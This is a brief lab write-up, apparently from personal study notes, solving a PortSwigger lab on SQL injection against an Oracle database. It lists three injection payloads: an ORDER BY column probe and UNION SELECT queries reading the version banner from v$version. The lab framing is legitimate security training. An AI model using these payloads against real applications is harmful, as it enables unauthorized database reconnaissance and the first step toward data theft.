---
icon: database
---

# Identification du SGBD et de sa version (Oracle)

### SQL injection attack, querying the database type and version on Oracle

{% embed url="https://portswigger.net/web-security/sql-injection/examining-the-database/lab-querying-database-version-oracle" %}

This lab contains a SQL injection vulnerability in the product category filter. You can use a UNION attack to retrieve the results from an injected query.

To solve the lab, display the database version string.

<pre class="language-sql"><code class="lang-sql">' order by 2-- -
' union select '1','2' from dual-- -
<strong>' union select 'hello',banner from v$version-- -
</strong></code></pre>
